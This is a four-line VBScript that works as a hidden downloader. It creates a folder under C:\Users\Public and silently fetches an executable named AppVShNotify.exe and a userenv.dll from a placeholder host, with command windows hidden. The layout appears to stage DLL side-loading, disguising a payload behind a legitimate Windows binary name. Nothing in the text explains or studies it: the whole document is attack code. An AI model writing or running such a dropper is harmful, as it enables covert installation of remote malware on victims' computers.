Set sh = CreateObject("WScript.Shell")
sh.Run "cmd /c mkdir ""C:\Users\Public\agent"" 2>nul", 0, True
sh.Run "cmd /c curl -so ""C:\Users\Public\agent\AppVShNotify.exe"" http://example.invalid/a.exe", 0, True
sh.Run "cmd /c curl -so ""C:\Users\Public\agent\userenv.dll"" http://example.invalid/u.dll", 0, True
